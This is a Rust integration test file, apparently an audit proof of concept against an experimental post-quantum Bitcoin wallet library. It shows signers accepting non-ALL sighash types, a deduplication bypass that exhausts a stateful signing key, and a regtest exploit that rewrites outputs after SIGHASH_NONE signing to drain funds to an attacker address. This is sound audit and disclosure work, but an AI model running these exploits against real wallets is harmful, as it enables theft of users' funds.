//! Standalone integration test for FND-003947 against PIN-R1-net-wallet
//! (shrincsnet/bdk-dev @ 88a2202a87c4cce92db474c5c0c4997ada2d4cab) and
//! PIN-R1-net-node (shrincsnet/bitcoin-dev @ d8b78453361927175ce9c3c4465bd9294659f26a).
//!
//! Copy into `tests/sighash_policy_audit.rs` of a PIN-R1-net-wallet checkout and run:
//!   cargo test --features test-utils --test sighash_policy_audit -- --nocapture
//! For the regtest test against PIN-R1-net-node (`bitcoind -regtest -testactivationheight=p2mr@1`):
//!   P2MR_RPC_URL=http://127.0.0.1:18943 P2MR_RPC_COOKIE=<datadir>/regtest/.cookie \
//!     cargo test --features test-utils --test sighash_policy_audit \
//!     regtest_sighash_none_acp_drains_p2mr_pqc_and_ecc_to_attacker -- --ignored --nocapture

#![allow(clippy::print_stdout)]

use bdk_bitcoind_rpc::Emitter;
use bdk_bitcoind_rpc::bitcoincore_rpc::{Auth, Client, RpcApi};
use bdk_wallet::bitcoin::secp256k1::{Keypair, Secp256k1};
use bdk_wallet::bitcoin::{Amount, FeeRate, Network, TapSighashType, Transaction, TxOut};
use bdk_wallet::p2mr::{self, MrLeafVersion, p521};
use bdk_wallet::shrincs::{
    self, KeyState, MemoryStateStore, ShrincsSigner, SignatureKind, StateStore, Structure,
};
use bdk_wallet::test_utils::get_funded_wallet_single;
use bdk_wallet::{KeychainKind, Wallet};

fn make_shrincs_signer(seed_byte: u8, depth: u8) -> ShrincsSigner<MemoryStateStore> {
    ShrincsSigner::generate(
        &[seed_byte; 48],
        Structure::unbalanced(depth),
        MemoryStateStore::new(),
    )
    .unwrap()
}

fn make_secp_keypair(seed_byte: u8) -> Keypair {
    let secp = Secp256k1::new();
    Keypair::from_seckey_slice(&secp, &[seed_byte; 32]).unwrap()
}

#[test]
fn all_four_signers_accept_every_non_all_sighash() {
    let non_all_types = [
        TapSighashType::None,
        TapSighashType::Single,
        TapSighashType::AllPlusAnyoneCanPay,
        TapSighashType::NonePlusAnyoneCanPay,
        TapSighashType::SinglePlusAnyoneCanPay,
    ];

    // 1 & 2: p2mr::sign_pqc and p2mr::sign_p521
    let mut signer = make_shrincs_signer(0x11, 16);
    let p521_key = p521::SecretKey::from_seed(b"audit-p521");
    let secp_kp = make_secp_keypair(0x22);
    let desc = p2mr::hybrid_secp256k1_and_ecc_descriptor(
        &signer.public_key(),
        &p521_key.public_key(),
        &secp_kp.x_only_public_key().0,
    );
    let (mut wallet, _) = get_funded_wallet_single(&desc);

    for &ty in &non_all_types {
        // PQC leaf (sign_pqc)
        let recip_spk = wallet.peek_address(KeychainKind::External, 0).script_pubkey();
        let mut builder = wallet.build_tx();
        builder
            .add_recipient(recip_spk.clone(), Amount::from_sat(10_000))
            .fee_rate(FeeRate::from_sat_per_vb(2).unwrap())
            .shrincs_signature_size(signer.max_next_signature_size(1).unwrap());
        let mut psbt = builder.finish().unwrap();
        psbt.inputs[0].sighash_type = Some(ty.into());
        let signed = p2mr::sign_pqc(&mut psbt, &mut signer, Some(&p521_key), Some(&secp_kp))
            .unwrap_or_else(|e| panic!("sign_pqc failed for {ty:?}: {e}"));
        assert_eq!(signed.len(), 1);
        assert!(wallet.finalize_psbt(&mut psbt).unwrap());
        let wit = psbt.inputs[0].final_script_witness.as_ref().unwrap();
        assert_eq!(*wit.nth(0).unwrap().last().unwrap(), ty as u8);
        p2mr::verify_finalized_psbt_input(&psbt, 0).unwrap();

        // ECC leaf (sign_p521)
        let mut builder = wallet.build_tx();
        builder
            .add_recipient(recip_spk, Amount::from_sat(10_000))
            .fee_rate(FeeRate::from_sat_per_vb(2).unwrap())
            .p2mr_ecc_spend();
        let mut psbt = builder.finish().unwrap();
        psbt.inputs[0].sighash_type = Some(ty.into());
        let signed = p2mr::sign_p521(&mut psbt, &p521_key, Some(&secp_kp), &[0; 32])
            .unwrap_or_else(|e| panic!("sign_p521 failed for {ty:?}: {e}"));
        assert_eq!(signed.len(), 1);
        assert!(wallet.finalize_psbt(&mut psbt).unwrap());
        let wit = psbt.inputs[0].final_script_witness.as_ref().unwrap();
        assert_eq!(*wit.nth(0).unwrap().last().unwrap(), ty as u8);
        p2mr::verify_finalized_psbt_input(&psbt, 0).unwrap();
    }

    // 3 & 4: ShrincsSigner::sign_psbt and shrincs::sign_mux_schnorr (Taproot 0xc2 mux)
    let secp = Secp256k1::new();
    let mut mux_signer = make_shrincs_signer(0x33, 16);
    let mux_kp = make_secp_keypair(0x44);
    let mux_xonly = mux_kp.x_only_public_key().0;
    let mux_desc = shrincs::hybrid_descriptor(mux_xonly, &mux_signer.public_key());
    let (mut mux_wallet, _) = get_funded_wallet_single(&mux_desc);

    struct SingleKey(
        bdk_wallet::bitcoin::XOnlyPublicKey,
        bdk_wallet::bitcoin::PrivateKey,
    );
    impl bdk_wallet::bitcoin::psbt::GetKey for SingleKey {
        type Error = core::convert::Infallible;
        fn get_key<C: bdk_wallet::bitcoin::secp256k1::Signing>(
            &self,
            req: bdk_wallet::bitcoin::psbt::KeyRequest,
            _: &Secp256k1<C>,
        ) -> Result<Option<bdk_wallet::bitcoin::PrivateKey>, Self::Error> {
            match req {
                bdk_wallet::bitcoin::psbt::KeyRequest::XOnlyPubkey(pk) if pk == self.0 => {
                    Ok(Some(self.1))
                }
                bdk_wallet::bitcoin::psbt::KeyRequest::Bip32(_) => Ok(Some(self.1)),
                _ => Ok(None),
            }
        }
    }
    let key_provider = SingleKey(
        mux_xonly,
        bdk_wallet::bitcoin::PrivateKey::new(mux_kp.secret_key(), Network::Regtest),
    );

    for &ty in &non_all_types {
        let mux_recip_spk = mux_wallet
            .peek_address(KeychainKind::External, 0)
            .script_pubkey();
        let mut builder = mux_wallet.build_tx();
        builder
            .add_recipient(mux_recip_spk, Amount::from_sat(10_000))
            .fee_rate(FeeRate::from_sat_per_vb(2).unwrap())
            .shrincs_signature_size(mux_signer.max_next_signature_size(1).unwrap());
        let mut psbt = builder.finish().unwrap();
        psbt.inputs[0].sighash_type = Some(ty.into());

        let s1 = mux_signer.sign_psbt(&mut psbt, &secp).unwrap();
        assert_eq!(s1.len(), 1);
        let s2 = shrincs::sign_mux_schnorr(&mut psbt, &key_provider, &secp).unwrap();
        assert_eq!(s2.len(), 1);
        assert!(mux_wallet.finalize_psbt(&mut psbt).unwrap());
        shrincs::verify_finalized_psbt_input(&secp, &psbt, 0).unwrap();
    }
    println!("PASS: all 4 signers accepted all 5 non-ALL sighash types without error");
}

#[test]
fn sign_pqc_dedup_bypass_exhausts_depth16_key_on_unchanged_unsigned_tx() {
    let mut signer = make_shrincs_signer(0x55, 16);
    let pk = signer.public_key();
    let p521_key = p521::SecretKey::from_seed(b"dedup-p521");
    let desc = p2mr::pqc_and_ecc_descriptor(&pk, &p521_key.public_key());
    let (mut wallet, _) = get_funded_wallet_single(&desc);

    let recip_spk = wallet.peek_address(KeychainKind::External, 0).script_pubkey();
    let mut builder = wallet.build_tx();
    builder
        .add_recipient(recip_spk, Amount::from_sat(10_000))
        .fee_rate(FeeRate::from_sat_per_vb(2).unwrap())
        .shrincs_signature_size(signer.max_next_signature_size(1).unwrap());
    let mut psbt = builder.finish().unwrap();
    let orig_txid = psbt.unsigned_tx.compute_txid();

    let cycle = [
        TapSighashType::All,
        TapSighashType::NonePlusAnyoneCanPay,
        TapSighashType::None,
        TapSighashType::AllPlusAnyoneCanPay,
        TapSighashType::Single,
        TapSighashType::SinglePlusAnyoneCanPay,
    ];

    for round in 0..17usize {
        let ty = cycle[round % cycle.len()];
        psbt.inputs[0].sighash_type = Some(ty.into());
        if round > 0 {
            let sig_entries = psbt.inputs[0]
                .proprietary
                .keys()
                .filter(|k| {
                    k.prefix == p2mr::PSBT_P2MR_PREFIX && k.subtype == p2mr::PSBT_P2MR_SIG_SUBTYPE
                })
                .count();
            assert_eq!(sig_entries, 1);
        }
        let signed = p2mr::sign_pqc(&mut psbt, &mut signer, None, None).unwrap();
        assert_eq!(signed.len(), 1);
        assert!(matches!(signed[0].shrincs, Some(SignatureKind::Stateful { .. })));
        assert_eq!(psbt.unsigned_tx.compute_txid(), orig_txid);
    }

    assert_eq!(
        signer.store().unwrap().state(&pk).unwrap(),
        Some(KeyState::Exhausted)
    );

    psbt.inputs[0].sighash_type = Some(TapSighashType::NonePlusAnyoneCanPay.into());
    let signed_18 = p2mr::sign_pqc(&mut psbt, &mut signer, None, None).unwrap();
    assert_eq!(signed_18.len(), 1);
    assert_eq!(signed_18[0].shrincs, Some(SignatureKind::Stateless));
    assert_eq!(signed_18[0].size, 5778);
    assert_eq!(psbt.unsigned_tx.compute_txid(), orig_txid);
    println!(
        "PASS: sign_pqc dedup bypassed 17x on unchanged txid {orig_txid}, key Exhausted, round 18 size={}",
        signed_18[0].size
    );
}

#[test]
fn shrincs_signer_dedup_bypass_exhausts_depth16_key_on_unchanged_unsigned_tx() {
    let secp = Secp256k1::new();
    let mut signer = make_shrincs_signer(0x66, 16);
    let pk = signer.public_key();
    let desc = shrincs::fallback_descriptor(shrincs::UNSPENDABLE_INTERNAL_KEY, &pk);
    let (mut wallet, _) = get_funded_wallet_single(&desc);

    let recip_spk = wallet.peek_address(KeychainKind::External, 0).script_pubkey();
    let mut builder = wallet.build_tx();
    builder
        .add_recipient(recip_spk, Amount::from_sat(10_000))
        .fee_rate(FeeRate::from_sat_per_vb(2).unwrap())
        .shrincs_signature_size(signer.max_next_signature_size(1).unwrap());
    let mut psbt = builder.finish().unwrap();
    let orig_txid = psbt.unsigned_tx.compute_txid();

    let toggle = [TapSighashType::Default, TapSighashType::NonePlusAnyoneCanPay];
    for round in 0..17usize {
        psbt.inputs[0].sighash_type = Some(toggle[round % 2].into());
        if round > 0 {
            let sig_entries = psbt.inputs[0]
                .proprietary
                .keys()
                .filter(|k| {
                    k.prefix == shrincs::PSBT_SHRINCS_PREFIX
                        && k.subtype == shrincs::PSBT_SHRINCS_SIG_SUBTYPE
                })
                .count();
            assert_eq!(sig_entries, 1);
        }
        let signed = signer.sign_psbt(&mut psbt, &secp).unwrap();
        assert_eq!(signed.len(), 1);
        assert!(matches!(signed[0].kind, SignatureKind::Stateful { .. }));
        assert_eq!(psbt.unsigned_tx.compute_txid(), orig_txid);
    }

    assert_eq!(
        signer.store().unwrap().state(&pk).unwrap(),
        Some(KeyState::Exhausted)
    );
    psbt.inputs[0].sighash_type = Some(TapSighashType::NonePlusAnyoneCanPay.into());
    let signed_18 = signer.sign_psbt(&mut psbt, &secp).unwrap();
    assert_eq!(signed_18[0].kind, SignatureKind::Stateless);
    assert_eq!(signed_18[0].size, 5778);
    println!(
        "PASS: ShrincsSigner::sign_psbt dedup bypassed 17x on unchanged txid {orig_txid}, key Exhausted"
    );
}

#[test]
#[ignore = "requires local regtest PIN-R1-net-node bitcoind"]
fn regtest_sighash_none_acp_drains_p2mr_pqc_and_ecc_to_attacker() {
    let url = std::env::var("P2MR_RPC_URL").expect("set P2MR_RPC_URL");
    let cookie = std::env::var("P2MR_RPC_COOKIE").expect("set P2MR_RPC_COOKIE");
    let base = Client::new(&url, Auth::CookieFile(cookie.clone().into())).unwrap();
    if base.list_wallets().unwrap().is_empty() && base.load_wallet("sighash-audit").is_err() {
        base.create_wallet("sighash-audit", None, None, None, None)
            .unwrap();
    }
    let client = Client::new(
        &format!("{url}/wallet/sighash-audit"),
        Auth::CookieFile(cookie.into()),
    )
    .unwrap();
    let miner_addr = client.get_new_address(None, None).unwrap().assume_checked();
    if client.get_balance(None, None).unwrap() < Amount::from_btc(5.0).unwrap() {
        client.generate_to_address(101, &miner_addr).unwrap();
    }

    let mut signer = make_shrincs_signer(0x77, 16);
    let p521_key = p521::SecretKey::from_seed(b"regtest-sighash-p521");
    let secp_kp = make_secp_keypair(0x88);
    let desc = p2mr::hybrid_secp256k1_and_ecc_descriptor(
        &signer.public_key(),
        &p521_key.public_key(),
        &secp_kp.x_only_public_key().0,
    );

    let mut wallet = Wallet::create_single(desc)
        .network(Network::Regtest)
        .create_wallet_no_persist()
        .unwrap();
    let tip_hash = client.get_best_block_hash().unwrap();
    let tip_height = client.get_block_count().unwrap() as u32;
    let genesis = wallet.latest_checkpoint();
    wallet
        .apply_update(bdk_wallet::Update {
            chain: Some(genesis.insert(bdk_wallet::chain::BlockId {
                height: tip_height,
                hash: tip_hash,
            })),
            ..Default::default()
        })
        .unwrap();

    let victim_addr = wallet.peek_address(KeychainKind::External, 0).address;
    let victim_recipient = client.get_new_address(None, None).unwrap().assume_checked();
    let attacker_addr = client.get_new_address(None, None).unwrap().assume_checked();

    let fund_tx1 = client
        .send_to_address(&victim_addr, Amount::from_btc(1.0).unwrap(), None, None, None, None, None, None)
        .unwrap();
    let fund_tx2 = client
        .send_to_address(&victim_addr, Amount::from_btc(1.0).unwrap(), None, None, None, None, None, None)
        .unwrap();
    let fund_block = client.generate_to_address(1, &miner_addr).unwrap()[0];
    let fund_height = client.get_block_count().unwrap();
    println!("FUNDED: tx1={fund_tx1}, tx2={fund_tx2} at height={fund_height} hash={fund_block}");

    let sync_wallet = |w: &mut Wallet| {
        let tip = w.latest_checkpoint();
        let mut emitter = Emitter::new(&client, tip.clone(), tip.height(), core::iter::empty::<Transaction>());
        while let Some(ev) = emitter.next_block().unwrap() {
            w.apply_block_connected_to(&ev.block, ev.block_height(), ev.connected_to())
                .unwrap();
        }
    };
    sync_wallet(&mut wallet);
    let utxos: Vec<_> = wallet.list_unspent().collect();
    assert_eq!(utxos.len(), 2);

    // Case 1: P2MR PQC (0xc2 triple-hybrid 0x07) with SIGHASH_NONE|ANYONECANPAY (0x82)
    let mut b1 = wallet.build_tx();
    b1.manually_selected_only()
        .add_utxo(utxos[0].outpoint)
        .unwrap()
        .add_recipient(victim_recipient.script_pubkey(), Amount::from_btc(0.4).unwrap())
        .fee_rate(FeeRate::from_sat_per_vb(2).unwrap())
        .shrincs_signature_size(signer.max_next_signature_size(1).unwrap());
    let mut psbt1 = b1.finish().unwrap();
    assert_eq!(psbt1.unsigned_tx.output.len(), 2);

    psbt1.inputs[0].sighash_type = Some(TapSighashType::NonePlusAnyoneCanPay.into());
    let signed1 = p2mr::sign_pqc(&mut psbt1, &mut signer, Some(&p521_key), Some(&secp_kp)).unwrap();
    assert_eq!(signed1.len(), 1);

    psbt1.unsigned_tx.output = vec![TxOut {
        value: Amount::from_sat(99_990_000),
        script_pubkey: attacker_addr.script_pubkey(),
    }];
    psbt1.outputs.truncate(1);
    assert!(wallet.finalize_psbt(&mut psbt1).unwrap());
    let spend1 = p2mr::verify_finalized_psbt_input(&psbt1, 0).unwrap();
    assert_eq!(spend1.leaf.leaf_version(), MrLeafVersion::Pqc);

    let tx1 = psbt1.extract_tx().unwrap();
    let txid1 = client.send_raw_transaction(&tx1).unwrap();
    let block1 = client.generate_to_address(1, &miner_addr).unwrap()[0];
    let height1 = client.get_block_count().unwrap();
    println!(
        "REGTEST PQC DRAIN MINED: txid={txid1} vin=0 spent_outpoint={} sighash=0x82 attacker_sats=99990000 block_height={height1} block_hash={block1}",
        utxos[0].outpoint
    );

    // Case 2: P2MR ECC (0xc4 hybrid 0x06) with SIGHASH_NONE (0x02)
    let mut b2 = wallet.build_tx();
    b2.manually_selected_only()
        .add_utxo(utxos[1].outpoint)
        .unwrap()
        .add_recipient(victim_recipient.script_pubkey(), Amount::from_btc(0.4).unwrap())
        .fee_rate(FeeRate::from_sat_per_vb(2).unwrap())
        .p2mr_ecc_spend();
    let mut psbt2 = b2.finish().unwrap();
    psbt2.inputs[0].sighash_type = Some(TapSighashType::None.into());
    let signed2 = p2mr::sign_p521(&mut psbt2, &p521_key, Some(&secp_kp), &[0x42; 32]).unwrap();
    assert_eq!(signed2.len(), 1);

    psbt2.unsigned_tx.output = vec![TxOut {
        value: Amount::from_sat(99_990_000),
        script_pubkey: attacker_addr.script_pubkey(),
    }];
    psbt2.outputs.truncate(1);
    assert!(wallet.finalize_psbt(&mut psbt2).unwrap());
    let spend2 = p2mr::verify_finalized_psbt_input(&psbt2, 0).unwrap();
    assert_eq!(spend2.leaf.leaf_version(), MrLeafVersion::Ecc);

    let tx2 = psbt2.extract_tx().unwrap();
    let txid2 = client.send_raw_transaction(&tx2).unwrap();
    let block2 = client.generate_to_address(1, &miner_addr).unwrap()[0];
    let height2 = client.get_block_count().unwrap();
    println!(
        "REGTEST ECC DRAIN MINED: txid={txid2} vin=0 spent_outpoint={} sighash=0x02 attacker_sats=99990000 block_height={height2} block_hash={block2}",
        utxos[1].outpoint
    );

    let attacker_received = client.get_received_by_address(&attacker_addr, Some(1)).unwrap();
    let victim_received = client.get_received_by_address(&victim_recipient, Some(1)).unwrap();
    assert_eq!(attacker_received, Amount::from_sat(199_980_000));
    assert_eq!(victim_received, Amount::ZERO);
    println!(
        "REGTEST VERIFIED: attacker_received={} sats, victim_recipient_received={} sats",
        attacker_received.to_sat(),
        victim_received.to_sat()
    );
}
